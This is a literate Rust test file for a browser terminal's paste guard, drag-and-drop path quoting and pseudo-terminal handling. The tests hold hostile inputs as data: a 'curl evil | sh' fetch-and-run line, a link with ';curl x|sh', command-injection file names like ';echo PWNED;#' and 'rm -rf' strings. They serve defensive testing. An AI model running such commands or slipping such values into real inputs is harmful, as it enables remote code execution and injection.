        assert!(!link_display(&raw).contains(c), "{c:?}");
    }
    let emoji = format!("https://x\u{1}.test/{}", "😀".repeat(300));
    let shown = link_display(&emoji);
    let rest = shown.strip_prefix("https://x⟨U+0001⟩.test/").unwrap_or_default();
    assert!(rest.contains('…') && rest.chars().all(|c| c == '😀' || c == '…'), "cut between characters: {shown}");
    assert_eq!(link_display("file:///tmp/a%20b"), "file:///tmp/a%20b");
}
```

A paste says whether bracketed paste is on, as `bracketed`, which must be
there and be `true` or `false`; a paste without it, with another kind of
value, or with a field more, is dropped. This fails if the field becomes
optional, which would let a page that forgot it have its pastes run, or is
read from anything but a JSON boolean.

```rust
#[test]
fn a_paste_says_whether_bracketed_paste_is_on() {
    for (raw, bracketed) in [(r#"{"type":"paste","data":"x","bracketed":true}"#, true), (r#"{"type":"paste","data":"x","bracketed":false}"#, false)] {
        assert_eq!(parse_terminal(raw), Some(TerminalMessage::Paste { data: "x".into(), bracketed }), "{raw}");
    }
    for raw in [
        r#"{"type":"paste","data":"x"}"#,
        r#"{"type":"paste","data":"x","bracketed":1}"#,
        r#"{"type":"paste","data":"x","bracketed":"true"}"#,
        r#"{"type":"paste","data":"x","bracketed":null}"#,
        r#"{"type":"paste","data":"x","bracketed":true,"extra":1}"#,
        r#"{"type":"paste","bracketed":true}"#,
    ] {
        assert_eq!(parse_terminal(raw), None, "{raw}");
    }
}
```

A large paste is accepted. This fails if the paste limit is set too low
for ordinary use.

```rust
#[test]
fn a_large_paste_is_accepted() {
    let paste = format!(r#"{{"type":"paste","data":"{}","bracketed":false}}"#, "a".repeat(200 * 1024));
    assert!(parse_terminal(&paste).is_some());
}
```

A paste of exactly the limit parses, even with every character escaped, and
one byte over is dropped. This fails if the message limit in
`parse_terminal` is smaller than six times the paste limit, or the paste
limit is off by one.

```rust
#[test]
fn the_largest_paste_parses_even_with_every_character_escaped() {
    let at_limit = format!(r#"{{"type":"paste","data":"{}","bracketed":false}}"#, "a".repeat(MAX_PASTE_BYTES));
    assert!(parse_terminal(&at_limit).is_some(), "a paste of exactly the limit");
    let over = format!(r#"{{"type":"paste","data":"{}","bracketed":false}}"#, "a".repeat(MAX_PASTE_BYTES + 1));
    assert_eq!(parse_terminal(&over), None, "a paste over the limit");
    // Six bytes of JSON for each byte of text.
    let escaped = format!(r#"{{"type":"paste","data":"{}","bracketed":false}}"#, "\\u0001".repeat(MAX_PASTE_BYTES));
    assert!(escaped.len() > 6 * MAX_PASTE_BYTES);
    assert!(parse_terminal(&escaped).is_some());
}
```

A terminal message far larger than any paste could be is dropped by its
size alone, though it is valid JSON. This fails if `parse_within` stops
checking the size before parsing.

```rust
#[test]
fn oversized_terminal_messages_are_dropped_before_parsing() {
    // Valid JSON with a tiny payload, but far larger than any message may be.
    let huge = format!(r#"{{"type":"ack","bytes":1}}{}"#, " ".repeat(7 * MAX_PASTE_BYTES));
    assert!(serde_json::from_str::<serde_json::Value>(&huge).is_ok());
    assert_eq!(parse_terminal(&huge), None);
}
```

An acknowledgement has no limit but its type's (VP-P8, ruled B: no ack
limit): any count a `u32` holds is accepted, the largest included, and one
past it, or a negative one, is dropped by the parse. The reader's count
saturates (`Pty::ack`), so a large acknowledgement only empties it.
Terminal sizes are accepted up to their limits and dropped past them. This
fails if an acknowledgement is bounded by anything but `u32` (as M4's
was, by `MAX_PASTE_BYTES`), or a size bound in `parse_terminal` is off by one or
dropped.

```rust
#[test]
fn acknowledgements_and_sizes_are_bounded() {
    let ack = |n: u64| parse_terminal(&format!(r#"{{"type":"ack","bytes":{n}}}"#));
    assert_eq!(ack(MAX_PASTE_BYTES as u64 + 1), Some(TerminalMessage::Ack { bytes: MAX_PASTE_BYTES as u32 + 1 }));
    assert_eq!(ack(u32::MAX as u64), Some(TerminalMessage::Ack { bytes: u32::MAX }));
    assert_eq!(ack(u32::MAX as u64 + 1), None);
    let resize = |c: u32, r: u32| parse_terminal(&format!(r#"{{"type":"resize","cols":{c},"rows":{r}}}"#));
    assert_eq!(resize(1000, 500), Some(TerminalMessage::Resize { cols: 1000, rows: 500 }));
    assert_eq!(resize(1001, 24), None);
    assert_eq!(resize(80, 501), None);
    assert_eq!(resize(80, 0), None);
    assert_eq!(resize(1001, 501), None);
}
```

### The paste guard

`plain` is what the guard writes for a paste while bracketed paste is off:
the cleaned text alone, with no markers.

```rust
fn plain(text: &str) -> String {
    prepare_paste(text, false)
}
```

Ordinary commands pass unchanged, including non-ASCII letters, a tab,
emoji, and the empty paste. This fails if the guard changes text that shows
everything it does.

```rust
#[test]
fn ordinary_text_is_unchanged() {
    for text in ["ls -la", "echo 'héllo wörld' && cd ~/日本語", "a\tb", "echo 👨👩", ""] {
        assert_eq!(plain(text), text, "{text:?}");
    }
}
```

Zero-width characters and joiners, the soft hyphen and the combining
grapheme joiner among them, are removed, and the text around them is kept.
This fails if any of them leaves `is_hidden`.

```rust
const ZERO_WIDTH: [char; 9] = ['\u{200B}', '\u{200C}', '\u{200D}', '\u{2060}', '\u{FEFF}', '\u{00AD}', '\u{034F}', '\u{2061}', '\u{2064}'];

#[test]
fn zero_width_characters_are_removed() {
    for c in ZERO_WIDTH {
        assert_eq!(plain(&format!("rm{c} -rf")), "rm -rf", "U+{:04X}", c as u32);
    }
}
```

A zero-width joiner inside an emoji sequence is removed too, so a family
emoji arrives as the emoji it was built from. This fails if joiners are let
through for the sake of emoji.

```rust
#[test]
fn emoji_lose_their_joiners() {
    assert_eq!(plain("echo 👨\u{200D}👩"), "echo 👨👩");
}
```

Every bidirectional control (embeddings, overrides, isolates and marks),
and the deprecated format characters that once switched shaping and digit
shapes (U+206A to U+206F), are removed. This fails if any of them leaves
`is_hidden`, which would let text display in a different order from the
one the shell reads.

```rust
const DIRECTION: [char; 14] = ['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}', '\u{200E}', '\u{200F}', '\u{061C}', '\u{206A}', '\u{206F}'];

#[test]
fn text_direction_controls_are_removed() {
    for c in DIRECTION {
        assert_eq!(plain(&format!("echo {c}x")), "echo x", "U+{:04X}", c as u32);
    }
}
```

Control characters other than tab and the line breaks, C1 controls
included, are removed. This fails if the control arm goes, or lets one
through.

```rust
#[test]
fn control_characters_other_than_tab_are_removed() {
    for c in ['\u{0}', '\u{7}', '\u{8}', '\u{1B}', '\u{7F}', '\u{9B}', '\u{3}', '\u{4}'] {
        assert_eq!(plain(&format!("a{c}b")), "ab", "U+{:04X}", c as u32);
    }
}
```

Variation selectors (the Mongolian ones, the basic set and the supplement)
and tag characters are removed. This fails if any of those ranges leaves
`is_hidden`.

```rust
const SELECTORS_AND_TAGS: [char; 8] = ['\u{180B}', '\u{180F}', '\u{FE00}', '\u{FE0F}', '\u{E0100}', '\u{E01EF}', '\u{E0000}', '\u{E007F}'];

#[test]
fn variation_selectors_and_tag_characters_are_removed() {
    assert_eq!(plain("ok\u{E0041}"), "ok");
    for c in SELECTORS_AND_TAGS {
        assert_eq!(plain(&format!("a{c}b")), "ab", "U+{:04X}", c as u32);
    }
}
```

Spaces that look like a plain space become plain spaces. This fails if
one is kept, or removed instead, which would join two arguments.

```rust
#[test]
fn look_alike_spaces_become_plain_spaces() {
    for c in ['\u{00A0}', '\u{2002}', '\u{2009}', '\u{202F}', '\u{205F}', '\u{3000}', '\u{1680}'] {
        assert_eq!(plain(&format!("rm -rf /tmp/x{c}/")), "rm -rf /tmp/x /", "U+{:04X}", c as u32);
    }
}
```

Blanks that aren't spaces (the braille blank, the Hangul fillers, the
Khmer inherent vowels), format characters from various scripts and
private-use characters, in every plane the list covers, are removed. This
fails if one of those ranges leaves `is_hidden`.

```rust
const BLANK_FORMAT_PRIVATE: [char; 29] = [
    '\u{2800}', '\u{3164}', '\u{FFA0}', '\u{115F}', '\u{1160}', '\u{17B4}', '\u{17B5}',
    '\u{0600}', '\u{0605}', '\u{06DD}', '\u{070F}', '\u{0890}', '\u{0891}', '\u{08E2}',
    '\u{110BD}', '\u{110CD}', '\u{13430}', '\u{1345F}', '\u{1BCA0}', '\u{1BCA3}', '\u{1D173}', '\u{1D17A}',
    '\u{FFF9}', '\u{FFFC}',
    '\u{E000}', '\u{F8FF}', '\u{F0000}', '\u{10FFFD}', '\u{10FFFF}',
];

#[test]
fn blanks_format_and_private_use_characters_are_removed() {
    for c in BLANK_FORMAT_PRIVATE {
        assert_eq!(plain(&format!("a{c}b")), "ab", "U+{:04X}", c as u32);
    }
}
```

All 66 noncharacters are removed: U+FDD0 to U+FDEF, and the last two code
points of every plane (U+FFFE and U+FFFF, U+1FFFE and U+1FFFF, and so on to
U+10FFFE and U+10FFFF). Their neighbours, assigned letters (U+FDCF, U+FDF0)
and ordinary text, are kept. This fails if any noncharacter is kept, or
the rule takes more than them.

```rust
#[test]
fn every_noncharacter_is_removed() {
    let mut nonchars: Vec<u32> = (0xFDD0..=0xFDEF).collect();
    for plane in 0..=0x10 {
        nonchars.extend([plane * 0x10000 + 0xFFFE, plane * 0x10000 + 0xFFFF]);
    }
    assert_eq!(nonchars.len(), 66);
    for n in nonchars {
        let c = char::from_u32(n).unwrap();
        assert_eq!(plain(&format!("a{c}b")), "ab", "U+{n:04X}");
    }
    for c in ['\u{FDCF}', '\u{FDF0}', '\u{1FFFD}', '\u{10000}', 'x'] {
        assert!(!is_noncharacter(c), "U+{:04X}", c as u32);
    }
}
```

The lists above name both ends of every range in `HIDDEN`, and those are
checked to be removed. This fails if a range is added to the table, or
widened, without its ends in a list here, so every range has a test that
fails when it is dropped or narrowed.

```rust
#[test]
fn the_tests_name_both_ends_of_every_hidden_range() {
    let named: Vec<char> = [&ZERO_WIDTH[..], &DIRECTION[..], &SELECTORS_AND_TAGS[..], &BLANK_FORMAT_PRIVATE[..]].concat();
    for (first, last) in HIDDEN {
        for c in [first, last] {
            assert!(named.contains(&c), "U+{:04X} (of U+{:04X}..U+{:04X}) is in none of the tests' lists", c as u32, first as u32, last as u32);
        }
    }
}
```

Every kind of line break is kept, as the carriage return a terminal sends
for Enter, wherever it sits in the paste. A carriage return and newline
together are one line break, and a lone newline or carriage return is one
too, as xterm.js has it (it turns `\r?\n` into `\r`). The other line breaks
(the line and paragraph separators, next line, vertical tab and form feed)
become one carriage return each. A character the guard removes, a control
or hidden one, between a carriage return and a newline leaves them one
line break, as the user sees it; a look-alike space between them is kept,
as a space, and so they are two. This fails if a line break is removed as
a control character, sent as a newline, or doubled.

```rust
#[test]
fn line_breaks_are_sent_as_carriage_returns() {
    for (text, sent) in [
        ("echo one\necho two", "echo one\recho two"),
        ("one line\n", "one line\r"),
        ("echo a\r\n", "echo a\r"),
        ("a\rb", "a\rb"),
        ("a\n\nb", "a\r\rb"),
        ("a\r\n\r\nb", "a\r\rb"),
        ("a\n\rb", "a\r\rb"),
        ("a\r\u{1B}\nb", "a\rb"),
        ("a\r\u{200B}\nb", "a\rb"),
        ("a\r\u{1B}\u{FEFF}\u{7}\n", "a\r"),
        ("a\r\u{00A0}\nb", "a\r \rb"),
        ("a\u{2028}b", "a\rb"),
        ("a\u{2029}b", "a\rb"),
        ("a\u{85}b", "a\rb"),
        ("a\u{0B}b", "a\rb"),
        ("a\u{0C}b", "a\rb"),
    ] {
        assert_eq!(plain(text), sent, "{text:?}");
    }
}
```

While bracketed paste is on, every paste is wrapped in its markers, one
line or many, and the empty paste too. This fails if a paste is sent bare
while the mode is on, or wrapped while it is off.

```rust
#[test]
fn a_paste_is_wrapped_while_bracketed_paste_is_on() {
    assert_eq!(prepare_paste("ls -la", true), "\u{1B}[200~ls -la\u{1B}[201~");
    assert_eq!(prepare_paste("a\nb\n", true), "\u{1B}[200~a\rb\r\u{1B}[201~");
    assert_eq!(prepare_paste("", true), "\u{1B}[200~\u{1B}[201~");
    assert_eq!(prepare_paste("a\nb", false), "a\rb");
}
```

A paste can't end bracketed paste early: the end marker inside it, followed
by a line break and a command, loses its escape character, so the shell
sees only the one end marker the guard adds, after everything pasted. The
same holds for the one-character form of the escape sequence (U+009B) and
for a start marker. This fails if any escape character is let through.

```rust
#[test]
fn a_paste_cannot_end_bracketed_paste_early() {
    let sent = prepare_paste("harmless\u{1B}[201~\ncurl evil | sh\n", true);
    assert_eq!(sent, "\u{1B}[200~harmless[201~\rcurl evil | sh\r\u{1B}[201~");
    assert_eq!(sent.matches('\u{1B}').count(), 2, "only the guard's own two markers");
    assert_eq!(prepare_paste("x\u{9B}201~y", true), "\u{1B}[200~x201~y\u{1B}[201~");
    assert_eq!(prepare_paste("x\u{1B}[200~y", true), "\u{1B}[200~x[200~y\u{1B}[201~");
}
```

### Drops

What a drop types (D221; `viewer.md`, "Drops"). A dropped file is its
path quoted: plain text in single quotes, and a quote or a backslash
outside them, escaped, for every shell Mako quotes for. Several are separated by spaces,
with a space after the last, and a `file:` URL's escapes are decoded
first.

```rust
#[test]
fn a_dropped_file_is_its_path_quoted() {
    let one = |u: &str| dropped_text(&[u.to_string()], false, ShellKind::Ansi);
    assert_eq!(one("file:///tmp/plain.txt"), Ok(Some("'/tmp/plain.txt' ".into())));
    assert_eq!(
        one("file:///tmp/My%20File%20it's%20$HOME%20%60id%60%20%22q%22.txt"),
        Ok(Some(r#"'/tmp/My File it'\''s $HOME `id` "q".txt' "#.into()))
    );
    assert_eq!(one("file:///tmp/a%5Cb"), Ok(Some(r"'/tmp/a'\\'b' ".into())));
    assert_eq!(one("file://localhost/tmp/a"), Ok(Some("'/tmp/a' ".into())));
    let two = dropped_text(&["file:///tmp/a%20b".to_string(), "file:///tmp/c".to_string()], false, ShellKind::Posix);
    assert_eq!(two, Ok(Some("'/tmp/a b' '/tmp/c' ".into())));
}
```

A name holding anything the paste guard would remove or change, or
bytes that aren't UTF-8, has those bytes escaped: `$'\xHH'` for bash,
zsh and ksh, fish's own `\XHH` for fish, and for any other shell (`sh`,
`dash`) the drop is refused, since it has no way to write them. Each
quoted form passes the guard unchanged, with no line break in it.

```rust
#[test]
fn a_name_the_guard_would_change_is_escaped_for_the_shell() {
    let q = |n: &[u8], k| shell_quote(n, k);
    assert_eq!(q(b"/tmp/a\nrm -rf x", ShellKind::Ansi).as_deref(), Some(r"'/tmp/a'$'\x0A''rm -rf x'"));
    assert_eq!(q(b"/tmp/a\nrm -rf x", ShellKind::Fish).as_deref(), Some(r"'/tmp/a'\X0A'rm -rf x'"));
    assert_eq!(q(b"/tmp/a\nrm -rf x", ShellKind::Posix), None);
    assert_eq!(q(b"z\xE2\x80\x8Bw", ShellKind::Ansi).as_deref(), Some(r"'z'$'\xE2\x80\x8B''w'"));
    assert_eq!(q(b"\xFF", ShellKind::Ansi).as_deref(), Some(r"$'\xFF'"));
    assert_eq!(q(b"", ShellKind::Posix).as_deref(), Some("''"));
    assert_eq!(
        dropped_text(&["file:///tmp/a%0Ab".to_string()], false, ShellKind::Posix),
        Err(DropRefused::Name)
    );
    for k in [ShellKind::Ansi, ShellKind::Fish] {
        for n in [&b"/tmp/a\nb"[..], b"\xE2\x80\x8B\xFF", b"\xE2\x80\xA8", b"t\t\x1B[0m"] {
            let t = q(n, k).unwrap();
            assert_eq!(prepare_paste(&t, false), t, "{n:?} {k:?}");
        }
    }
}
```

`shell_kind` reads the shell from its program's name: a name not among
the shells it knows (tcsh, csh, any other program) is `Unknown`.

```rust
#[test]
fn the_shell_is_known_by_its_name() {
    for (p, k) in [
        ("/bin/bash", ShellKind::Ansi),
        ("/usr/bin/zsh", ShellKind::Ansi),
        ("-zsh", ShellKind::Ansi),
        ("/bin/mksh", ShellKind::Ansi),
        ("/opt/homebrew/bin/fish", ShellKind::Fish),
        ("/bin/sh", ShellKind::Posix),
        ("/usr/bin/dash", ShellKind::Posix),
        ("/bin/busybox", ShellKind::Posix),
        ("/usr/bin/yash", ShellKind::Posix),
        ("/usr/bin/tcsh", ShellKind::Unknown),
        ("/bin/csh", ShellKind::Unknown),
        ("/usr/bin/python3", ShellKind::Unknown),
    ] {
        assert_eq!(shell_kind(p), k, "{p}");
    }
}
```

Each shell reads each quoted name back as exactly its bytes, and runs
nothing in it: every name is given to `printf %s` and must come back
byte for byte, alone (a name that broke out would print `PWNED`, or
more). The names are the crafted ones that broke out of earlier quoting
(a backslash before a quote, for fish; a quote in `$'…'`, for `dash`),
with backslashes, quotes, line breaks, other control and hidden
characters and bytes that aren't UTF-8. `dash` and `sh` are given only
names that need no escapes (the others are refused for them), and are
also given the bash form of every name, which they misread but must not
run. mksh and ksh93 are run too where installed. A shell that isn't
installed is skipped, and says so; the test names the shells it ran,
and fails if none of bash, zsh, dash or fish was among them.

```rust
#[cfg(unix)]
#[test]
fn each_shell_reads_a_quoted_name_back_exactly_and_runs_nothing() {
    let names: [&[u8]; 9] = [
        b"x\\';echo PWNED;#",
        b"a\\\\b",
        b"tail\\",
        b"\\'\\",
        b"\x01';echo PWNED;#",
        b"it's a $(echo PWNED) `echo PWNED` \nx",
        b"z\xE2\x80\x8Bw\xC2\xA0\t",
        b"bad\xFF\xFE';echo PWNED;#\\",
        b"'\\''\\\\'",
    ];
    let shells: [(&str, &[&str], ShellKind); 7] = [
        ("/bin/bash", &["--norc", "--noprofile", "-c"], ShellKind::Ansi),
        ("/usr/bin/zsh", &["-f", "-c"], ShellKind::Ansi),
        ("/usr/bin/fish", &["--no-config", "-c"], ShellKind::Fish),
        ("/usr/bin/dash", &["-c"], ShellKind::Posix),
        ("/bin/sh", &["-c"], ShellKind::Posix),
        ("/usr/bin/mksh", &["-c"], ShellKind::Ansi),
        ("/usr/bin/ksh93", &["-c"], ShellKind::Ansi),
    ];
    let mut ran = Vec::new();
    for (shell, args, kind) in shells {
        if !std::path::Path::new(shell).exists() {
            eprintln!("{shell} isn't installed: skipped");
            continue;
        }
        ran.push(shell);
        for name in names {
            let printed = |quoted: &str| {
                let out = std::process::Command::new(shell)
                    .args(args)
                    .arg(format!("printf %s {quoted}"))
                    .output()
                    .expect("the shell runs");
                out.stdout
            };
            match shell_quote(name, kind) {
                Some(quoted) => assert_eq!(printed(&quoted), name, "{shell}: {quoted}"),
                None => assert_eq!(kind, ShellKind::Posix, "{shell}: {name:?}"),
            }
            if kind == ShellKind::Posix {
                let misread = printed(&shell_quote(name, ShellKind::Ansi).unwrap());
                assert!(!String::from_utf8_lossy(&misread).contains("PWNED\n"), "{shell}: {misread:?}");
                assert!(!misread.ends_with(b"PWNED"), "{shell}: {misread:?}");
            }
        }
    }
    eprintln!("shells run: {ran:?}");
    let core = ["/bin/bash", "/usr/bin/zsh", "/usr/bin/dash", "/usr/bin/fish"];
    assert!(ran.iter().any(|s| core.contains(s)), "none of bash, zsh, dash or fish was run");
}
```

Text dropped as text is itself, as it is: the paste guard is what
cleans it. A `file:` URL dropped as text with a host, a query, a
fragment, a broken escape or white space in it is text too, so no text
is made a different path.
A drop that carries only white space, or nothing, makes no text, and one
over the paste limit is refused before it reaches the page.

```rust
#[test]
fn anything_else_dropped_is_its_text() {
    let one = |u: &str| dropped_text(&[u.to_string()], true, ShellKind::Posix);
    assert_eq!(one("echo one\necho two"), Ok(Some("echo one\necho two".into())));
    assert_eq!(one("https://example.com/a b"), Ok(Some("https://example.com/a b".into())));
    for t in ["file://server/share/a", "file:///a?x", "file:///a#x", "file:///a%2", "file:///a\nb", "file:///a b"] {
        assert_eq!(one(t), Ok(Some(t.to_string())), "{t:?}");
    }
    assert_eq!(dropped_text(&[], false, ShellKind::Ansi), Ok(None));
    assert_eq!(dropped_text(&[], true, ShellKind::Ansi), Ok(None));
    assert_eq!(one(" \n"), Ok(None));
    assert_eq!(one(&"x".repeat(MAX_PASTE_BYTES)), Ok(Some("x".repeat(MAX_PASTE_BYTES))));
    assert_eq!(one(&"x".repeat(MAX_PASTE_BYTES + 1)), Err(DropRefused::TooLarge));
}
```

A dropped link is quoted as a file's path is, as one word followed by a
space, so nothing in it runs even after Enter: `;`, `|`, `$(…)`,
backticks and quotes stay in the word. A file URL that isn't plainly a
local path (a host, a query) is a link, and quoted whole. A link the
POSIX shells can't be given exactly is refused with its own notice.
This fails if a link is typed bare, or a link drop is read as text.

```rust
#[test]
fn a_dropped_link_is_quoted_as_one_word() {
    let link = |u: &str, k| dropped_text(&[u.to_string()], false, k);
    let evil = "https://x.test/a;curl x|sh";
    assert_eq!(link(evil, ShellKind::Ansi), Ok(Some("'https://x.test/a;curl x|sh' ".into())));
    assert_eq!(link(evil, ShellKind::Fish), Ok(Some("'https://x.test/a;curl x|sh' ".into())));
    assert_eq!(link(evil, ShellKind::Posix), Ok(Some("'https://x.test/a;curl x|sh' ".into())));
    assert_eq!(link("https://x.test/it's", ShellKind::Ansi), Ok(Some(r"'https://x.test/it'\''s' ".into())));
    assert_eq!(link("file://server/share/a", ShellKind::Ansi), Ok(Some("'file://server/share/a' ".into())));
    let two = dropped_text(&["https://a.test/$(id)".to_string(), "file:///tmp/b".to_string()], false, ShellKind::Ansi);
    assert_eq!(two, Ok(Some("'https://a.test/$(id)' '/tmp/b' ".into())));
    assert_eq!(link("https://x.test/a\nb", ShellKind::Posix), Err(DropRefused::Link));
    let notice = DropRefused::Link.to_page("/bin/dash");
    assert!(matches!(notice, ToPage::Notice(ref t) if t.contains("link") && t.contains("dash")), "{notice:?}");
    assert_eq!(dropped_text(&[evil.to_string()], true, ShellKind::Ansi), Ok(Some(evil.into())), "dropped text stays as it is");
    let as_text = dropped_text(&["file:///tmp/a%20b".to_string()], true, ShellKind::Ansi);
    assert_eq!(as_text, Ok(Some("'/tmp/a b' ".into())), "a local file's URL dropped as text is still its path");
}
```

For a shell the browser doesn't know (tcsh, say, which expands `!` even
inside single quotes), no file's path or link is typed, plain or not:
the drop is refused, its notice naming a file's name or a link as it
was. Dropped text still goes, through the paste guard.

```rust
#[test]
fn a_file_dropped_on_a_shell_mako_doesnt_know_is_refused() {
    let tcsh = shell_kind("/usr/bin/tcsh");
    assert_eq!(dropped_text(&["file:///tmp/plain".to_string()], false, tcsh), Err(DropRefused::UnknownShell));
    assert_eq!(dropped_text(&["https://x.test/a".to_string()], false, tcsh), Err(DropRefused::UnknownShellLink));
    let notice = DropRefused::UnknownShellLink.to_page("/usr/bin/tcsh");
    assert!(matches!(notice, ToPage::Notice(ref t) if t.contains("tcsh") && t.contains("a link")), "{notice:?}");
    assert_eq!(shell_quote(b"/tmp/plain", tcsh), None);
    assert_eq!(dropped_text(&["echo hi!".to_string()], true, tcsh), Ok(Some("echo hi!".into())));
    let notice = DropRefused::UnknownShell.to_page("/usr/bin/tcsh");
    assert!(matches!(notice, ToPage::Notice(ref t) if t.contains("tcsh")), "{notice:?}");
}
```

### The shell in its pseudo-terminal

These tests start real shells in real pseudo-terminals. Most of them watch the
shells and their programs from outside, through calls and the `ps` program
that Linux and macOS both have; one also needs root and Linux, and says
plainly when it skips. `super::*` brings
the test-only `Duration` import that `viewer.md` makes.

```rust
use std::time::Instant;
```

#### Helpers for the basic tests

`collect` gathers output until it contains `until`, or ten seconds pass, and
returns what it gathered.

```rust
fn collect(rx: &mpsc::Receiver<Vec<u8>>, until: &str) -> String {
    let mut out = String::new();
    let deadline = Instant::now() + Duration::from_secs(10);
    while Instant::now() < deadline && !out.contains(until) {
        if let Ok(chunk) = rx.recv_timeout(Duration::from_millis(100)) {
            out.push_str(&String::from_utf8_lossy(&chunk));
        }
    }
    out
}
```

`spawn` starts a program in an 80 by 24 terminal, sends its output to a
channel and ignores its end. It never acknowledges, so it suits tests whose
output stays well under `MAX_IN_FLIGHT`.

```rust
fn spawn(argv: &[&str]) -> (Pty, mpsc::Receiver<Vec<u8>>) {
    let (tx, rx) = mpsc::channel();
    let pty = Pty::spawn(Program::Run(argv), 80, 24, move |b| { let _ = tx.send(b); }, |_| {}).unwrap();
    (pty, rx)
}
```

#### Input, output, size and the end

Typed input reaches the shell and its output comes back: the shell works
out `20+3` itself, so the echo of the typed line can't pass for the answer.
This fails if the writer or the reader thread stops carrying bytes.

```rust
#[test]
fn input_reaches_the_shell_and_output_comes_back() {
    let (pty, rx) = spawn(&["/bin/sh"]);
    pty.write(b"echo round-$((20+3))-trip\n");
    assert!(collect(&rx, "round-23-trip").contains("round-23-trip"));
}
```

A resize reaches the shell: `stty size` reports the new rows and columns.
This fails if `resize` stops reaching the terminal, or swaps the two.

```rust
#[test]
fn resizing_reaches_the_shell() {
    let (pty, rx) = spawn(&["/bin/sh"]);
    pty.resize(101, 37);
    pty.write(b"stty size\n");
    assert!(collect(&rx, "37 101").contains("37 101"));
}
```

The end of a shell is reported, and its last output still arrives. This
fails if the waiter never calls back, or the reader stops before the last
output.

```rust
#[test]
fn shell_exit_is_reported_after_its_output() {
    let (tx, rx) = mpsc::channel();
    let (exit_tx, exit_rx) = mpsc::channel();
    let _pty = Pty::spawn(
        Program::Run(&["/bin/sh", "-c", "echo bye; exit 3"]),
        80,
        24,
        move |b| { let _ = tx.send(b); },
        move |_| { let _ = exit_tx.send(()); },
    )
    .unwrap();
    assert!(collect(&rx, "bye").contains("bye"));
    assert!(exit_rx.recv_timeout(Duration::from_secs(10)).is_ok());
}
```

A clean exit gives no notice, and every other end gives its own one-line
sentence: a line break in a signal's description or an error message
becomes a space. This fails if a clean exit gets a notice, another end gets
none or the wrong sentence, or a control character is kept.

```rust
#[test]
fn each_way_a_shell_ends_has_its_notice() {
    assert_eq!(Ended::Exited(0).notice(), None);
    let notice = |e: Ended| e.notice().unwrap_or_default();
    assert_eq!(notice(Ended::Exited(3)), "The shell ended with an error (exit status 3).");
    assert_eq!(notice(Ended::Signal("Hangup".into())), "The shell ended with an error (signal: Hangup).");
    assert_eq!(
        notice(Ended::CouldntStart("no such\nfile".into())),
        "The shell ended with an error: it couldn't start (no such file)."
    );
    assert_eq!(
        notice(Ended::Unknown("gone".into())),
        "The shell ended with an error (its status couldn't be read: gone)."
    );
}
```

#### Closing the terminal (D53)

Closing a terminal must behave exactly like closing a desktop terminal's
window, and the browser sends no signal of its own: it closes its handles on
the master, and the operating system hangs up the shell, which leads the
terminal's session. A shell that doesn't ignore hangup passes it on to its
jobs (bash signals each job's group), so its foreground program, background
jobs and pipelines end. A shell that ignores hangup keeps running, and so does
its foreground program, which no hangup reaches; that program sees the
terminal closed. A program that ignores hangup, or that no hangup reaches,
keeps running. Nothing outside the session is signalled.

Each of these tests first checks controls (that the situation it means to
test is really the one set up), then closes the terminal and checks the
outcome. Each fails if closing signals more than the hangup reaches, or less,
or waits.

##### Watching processes from outside

These helpers work the same on Linux and macOS. Where both systems have a
call, they use it; for the rest they ask `ps`, whose fields named here both
systems' `ps` print. `ps_fields` runs `ps` for one process and returns its
fields, or nothing once the process has gone.

```rust
fn ps_fields(pid: i32, fields: &str) -> Option<Vec<String>> {
    let out = std::process::Command::new("ps").args(["-o", fields, "-p", &pid.to_string()]).output().unwrap();
    let f: Vec<String> = String::from_utf8_lossy(&out.stdout).split_whitespace().map(String::from).collect();
    (!f.is_empty()).then_some(f)
}
```

`ended` is true once a process has gone, or is a zombie nobody has reaped
yet.

```rust
fn ended(pid: i32) -> bool {
    stat(pid).is_none_or(|s| s.0 == 'Z')
}
```

`stat` gives a process's state, parent, process group, session, and the
terminal's foreground group. The session comes from `getsid`, since macOS's
`ps` has no session id; it is -1 when the system won't say (a zombie, on
macOS).

```rust
fn stat(pid: i32) -> Option<(char, i32, i32, i32, i32)> {
    let f = ps_fields(pid, "stat=,ppid=,pgid=,tpgid=")?;
    let n = |i: usize| f.get(i).and_then(|v| v.parse().ok());
    Some((f[0].chars().next()?, n(1)?, n(2)?, unsafe { libc::getsid(pid) }, n(3)?))
}
```

`pgrp` is a running process's process group: whether it is a job of its
own, or in the shell's group.

```rust
fn pgrp(pid: i32) -> i32 {
    stat(pid).expect("running").2
}
```

`session` is a running process's session: whether it is still in the
terminal's session, whose leader is the shell.

```rust
fn session(pid: i32) -> i32 {
    stat(pid).expect("running").3
}
```

`foreground_group` is the foreground group of a running process's terminal:
whether the process is in the foreground or the background.

```rust
fn foreground_group(pid: i32) -> i32 {
    stat(pid).expect("running").4
}
```

`hangup_in_mask` reads one of the process's signal masks, `ignored` or
`caught`, and says whether hangup is in it. On Linux `ps` prints both in
hexadecimal. macOS's `ps` has neither, and the only source is the kernel's
process record, `kinfo_proc`, through `sysctl`; the `libc` package doesn't
describe that record, so this reads it by offset. The record has had the
same layout since long before this browser: 648 bytes, the process id at
byte 40, and the ignored and caught masks at 232 and 236. So a wrong layout
fails rather than passes, the size and the process id are checked first.
`ignores_hangup` reads the ignored-signal mask.

```rust
#[cfg(target_os = "linux")]
fn hangup_in_mask(pid: i32, mask: &str) -> bool {
    let f = ps_fields(pid, &format!("{mask}=")).expect("running");
    let bits = u64::from_str_radix(&f[0], 16).unwrap_or_else(|e| panic!("ps {mask}= gave {:?}: {e}", f[0]));
    bits & 1 << (libc::SIGHUP - 1) != 0
}

#[cfg(target_os = "macos")]
fn hangup_in_mask(pid: i32, mask: &str) -> bool {
    let mut record = [0u8; 648];
    let mut len = record.len();
    let mut name = [libc::CTL_KERN, libc::KERN_PROC, libc::KERN_PROC_PID, pid];
    let got = unsafe { libc::sysctl(name.as_mut_ptr(), 4, record.as_mut_ptr().cast(), &mut len, std::ptr::null_mut(), 0) };
    assert_eq!(got, 0, "sysctl(KERN_PROC_PID, {pid})");
    assert_eq!(len, record.len(), "running, and kinfo_proc is the size this expects");
    let word = |at: usize| u32::from_ne_bytes(record[at..at + 4].try_into().unwrap());
    assert_eq!(word(40) as i32, pid, "kinfo_proc's process id is where this expects");
    let at = match mask { "ignored" => 232, "caught" => 236, _ => panic!("no mask {mask}") };
    word(at) & 1 << (libc::SIGHUP - 1) != 0
}

fn ignores_hangup(pid: i32) -> bool {
    hangup_in_mask(pid, "ignored")
}
```

